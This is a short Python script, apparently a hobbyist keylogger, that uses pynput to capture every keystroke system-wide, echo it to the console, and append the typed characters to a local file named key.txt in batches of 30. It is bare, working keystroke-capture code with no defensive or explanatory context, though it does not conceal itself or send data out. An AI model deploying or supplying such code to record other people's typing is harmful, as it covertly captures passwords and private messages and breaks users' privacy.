from pynput import  keyboard
text=""
count=0
def on_press(key):
    global count,text
    print("key Pressed:", key)
    if isinstance(key, keyboard.KeyCode) and key.char.isascii():
        text += key.char
    count+=1
    print(count)
    if count == 30:
        print(text)
        count=0
        with open("key.txt", "a") as f:
            f.write(text+"\n")
        text=""
with keyboard.Listener(
    on_press=on_press,
   
) as listener:
    listener.join()
